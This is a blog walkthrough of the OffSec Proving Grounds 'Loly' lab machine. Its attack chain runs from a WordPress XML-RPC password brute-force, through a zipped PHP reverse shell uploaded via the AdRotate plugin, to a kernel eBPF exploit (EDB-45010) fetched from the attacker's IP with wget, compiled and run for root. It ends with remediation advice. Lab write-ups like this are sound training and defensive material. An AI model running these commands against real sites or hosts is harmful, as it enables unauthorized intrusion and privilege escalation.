---
layout: post
title: "Offsec Proving Grounds - Loly Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-10
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, wordpress, wpscan, adrotate, file-upload, kernel-exploit, cve-2017-16995]
img: ":2026-11-10-loly/thumbnail.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Loly
**Platform:** OffSec Proving Grounds
**Difficulty:** Intermediate
**OS:** Linux (Ubuntu 16.04)
**Status:** Completed

Loly is a WordPress-based Linux machine that chains three distinct weaknesses into a full compromise: weak credentials on a WordPress account, an unrestricted file upload in the AdRotate advertising plugin, and a kernel-level eBPF integer overflow vulnerability in Ubuntu 16.04. The machine is a good representation of the kind of path you encounter on OSCP — no single step is exotic, but each one requires understanding *why* the primitive works before the next step becomes available.

**Attack chain:**

1. Nmap → port 80 (nginx/1.10.3, WordPress)
2. WPScan → username `loly`, AdRotate plugin 5.8.6.2
3. WPScan xmlrpc brute-force → `loly:fernando`
4. AdRotate → Manage Media → upload zip containing PHP reverse shell
5. Shell extracted to `wp-content/banners/shell.php` → www-data
6. Kernel `4.4.0-31-generic` Ubuntu 16.04 → EDB-45010 → root

---

## Vulnerabilities

| Vulnerability                                        | Service           | Impact             |
|------------------------------------------------------|-------------------|--------------------|
| Weak WordPress credentials                           | WordPress HTTP    | Admin access       |
| AdRotate plugin file upload                          | WordPress plugin  | RCE as www-data    |
| Linux kernel 4.4.0-31 (CVE-2017-16995 / EDB-45010)   | Kernel            | root               |

---

## Reconnaissance

### Port Scan

| Port | Service | Version                      |
|------|---------|------------------------------|
| 80   | HTTP    | nginx/1.10.3 (Ubuntu 16.04)  |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

A single open port is an immediately narrowing signal — this machine's entire attack surface lives on port 80. The `nginx/1.10.3` banner is worth noting. That version shipped with Ubuntu 16.04, which puts the host OS in a known-vulnerable kernel range before we have even loaded the web application. The `-A` flag passed through to Nmap triggers OS detection, version detection, and default script scanning simultaneously, so we get service details and basic HTTP headers in one pass.

---

## Enumeration

### WordPress — WPScan

Navigating to port 80 reveals a WordPress installation at `http://loly.lc/wordpress/`. WordPress is a dense attack surface: it has its own authentication system, a plugin ecosystem with an uneven security track record, and a built-in XML-RPC endpoint that enables remote procedure calls — including credential brute-forcing — without touching the standard login form.

WPScan is the purpose-built tool for this surface. The `--enumerate ap,at,u` flags instruct it to enumerate all plugins, all themes, and all registered users:

```bash
# Full enumeration: plugins, themes, users
wpscan --url http://loly.lc/wordpress/ --enumerate ap,at,u
```

Results:

- WordPress 5.5 (flagged as insecure — several known CVEs exist for this version)
- Plugin: **AdRotate 5.8.6.2**
- User: **loly**
- XML-RPC endpoint: enabled

The AdRotate discovery is significant because earlier versions of that plugin have a documented file upload weakness — the media manager accepts zip archives and auto-extracts them into a web-accessible directory, with no validation of what the zip actually contains. The user enumeration gives us a confirmed login handle to target.

### Credential Brute-Force via XML-RPC

WordPress XML-RPC (`/xmlrpc.php`) exposes a `system.multicall` method that allows batching multiple `wp.getUsersBlogs` calls in a single HTTP request. This makes it far more efficient for password spraying than attacking the standard `wp-login.php` form, which renders a full HTML page per attempt. WPScan's `--password-attack xmlrpc` mode exploits exactly this:

```bash
wpscan --url http://loly.lc/wordpress/ \
  -U loly \
  -P /usr/share/wordlists/rockyou.txt \
  --password-attack xmlrpc
```

The attack returns `loly:fernando`. `fernando` is a common Spanish given name and appears in rockyou.txt — a reminder that password policy enforcement matters as much as software patching.

---

## Users and Credentials

| User | Password     | Source                     |
|------|--------------|----------------------------|
| loly | `fernando`   | WPScan xmlrpc brute-force  |

---

## Initial Foothold

### AdRotate Plugin — Arbitrary File Upload

With admin credentials in hand, logging into `/wp-admin/` as `loly:fernando` grants full WordPress administrator access. The path to code execution runs through the AdRotate plugin's media management interface.

Navigate to **AdRotate → Manage Media → Upload new file**. The plugin accepts zip archives, decompresses them server-side, and places the extracted contents into `wp-content/banners/` — a directory that is directly accessible over HTTP. There is no file type validation on what the zip contains, which means a PHP file inside the zip will be extracted and served as executable PHP by the web server.

Preparing the payload on Kali:

```bash
# Copy and configure the reverse shell
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
# Edit shell.php: set $ip = 192.168.45.191 and $port = 8000

# Package it
zip shell.zip shell.php
```

After uploading `shell.zip` through the AdRotate interface, the plugin extracts it to:

```text
/var/www/html/wordpress/wp-content/banners/shell.php
```

Start the listener, then trigger the shell with a direct HTTP request:

```bash
nc -lvnp 8000
curl http://loly.lc/wordpress/wp-content/banners/shell.php
```

The reverse connection arrives as `www-data`. Notice how the curl request does not need to authenticate — once the file is extracted, it is a publicly accessible resource. Any visitor to that URL would trigger the shell.

---

## Privilege Escalation

### Kernel Exploit — CVE-2017-16995 (EDB-45010)

The shell banner reveals the kernel version immediately:

```text
Linux 4.4.0-31-generic #50-Ubuntu SMP Wed Jul 13 00:07:12 UTC 2016
```

This is Ubuntu 16.04 with kernel `4.4.0-31`. That version is vulnerable to **CVE-2017-16995**, an integer overflow in the kernel's eBPF verifier introduced in Linux 4.4. The eBPF subsystem, originally designed for network packet filtering and later extended to general-purpose kernel instrumentation, performs static analysis on programs before allowing them to run. The verifier is supposed to reject programs that could access arbitrary kernel memory — but the integer overflow allows an attacker to construct a program that bypasses those checks, ultimately gaining write access to kernel memory and elevating to root.

The public exploit for this bug is EDB-45010, a C source file that compiles and runs directly on the target. GCC is available on the box, which means we do not need to cross-compile.

On Kali — pull the exploit and serve it:

```bash
searchsploit -m 45010
python3 -m http.server 80
```

On the target — fetch, compile, and execute:

```bash
cd /tmp
wget http://192.168.45.191/45010.c
gcc 45010.c -o priv
chmod +x priv
./priv
whoami  # root
```

**A note on Dirty Cow (CVE-2016-5195):** This kernel version is also within the range affected by Dirty Cow, the race condition in the copy-on-write memory subsystem that was widely used for privilege escalation in 2016 and 2017. However, the standard Dirty Cow PoCs require linking against `-lcrypt -pthread`, and some variants are finicky about which Ubuntu patch level they will reliably trigger on. EDB-45010 compiled cleanly without extra flags here, making it the more reliable choice for this target.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

---

## What I Learned

**On WordPress enumeration:** WPScan's plugin enumeration catches issues that manual browsing almost never surfaces. AdRotate 5.8.6.2 is not in any headline CVE, but its file upload behavior is a straightforward logic flaw — the plugin trusts that administrators will only upload advertising assets. The lesson is that "admin-only" features are still worth auditing when the admin account itself is reachable via weak credentials.

**On XML-RPC brute-forcing:** WordPress XML-RPC has been a known attack vector since at least 2015. The `system.multicall` batching behavior was described in research by Sucuri in 2015 and has been documented in every WordPress hardening guide since. Disabling XML-RPC entirely, or restricting it by IP if WooCommerce or Jetpack require it, is a one-line nginx change. The fact that it was left enabled here is representative of how default configurations persist long after the risk is understood.

**On kernel exploit selection:** When multiple eBPF/kernel exploits apply to the same version, compile success is a real differentiator under time pressure. Having a mental note of which exploits require extra linker flags saves meaningful time on exam machines.

---

## Remediation Recommendations

**Weak WordPress credentials:** Enforce a strong password policy and consider disabling the default `admin` username. A web application firewall rule rate-limiting login attempts at the nginx level would slow brute-force attacks significantly.

**XML-RPC exposure:** Disable `/xmlrpc.php` entirely unless a specific integration requires it. In nginx, this is a single `deny all` location block. If XML-RPC must remain enabled, restrict access to known IP ranges at the web server level.

**AdRotate file upload:** Validate file types server-side before extraction — specifically, refuse to extract any file from a zip archive that does not match an expected media extension (jpg, png, gif, mp4). This logic belongs in the plugin, not in the administrator's judgment. Keeping WordPress plugins updated would have mitigated this; the vulnerability was patched in later AdRotate releases.

**Kernel version:** Ubuntu 16.04 reached end-of-life in April 2021. The correct remediation is OS-level migration to a supported Ubuntu LTS release with modern kernel versions. In the interim, applying the Ubuntu Security Notice patching the eBPF verifier (USN-3522-1, January 2018) would have closed CVE-2017-16995 on this installation.

---

## References

- **CVE-2017-16995** — NVD entry: <https://nvd.nist.gov/vuln/detail/CVE-2017-16995>
- **EDB-45010** — Exploit-DB: <https://www.exploit-db.com/exploits/45010>
- **CVE-2016-5195 (Dirty Cow)** — NVD entry: <https://nvd.nist.gov/vuln/detail/CVE-2016-5195>
- **Ubuntu Security Notice USN-3522-1** — eBPF kernel patch: <https://ubuntu.com/security/notices/USN-3522-1>
- **WordPress XML-RPC brute-force** — Sucuri Blog, "Brute Force Amplification Attacks Against WordPress XMLRPC," 2015: <https://blog.sucuri.net/2015/10/brute-force-amplification-attacks-against-wordpress-xmlrpc.html>
- **AdRotate Plugin** — WordPress Plugin Directory: <https://wordpress.org/plugins/adrotate/>
- **WPScan** — Tool documentation: <https://wpscan.com/documentation>
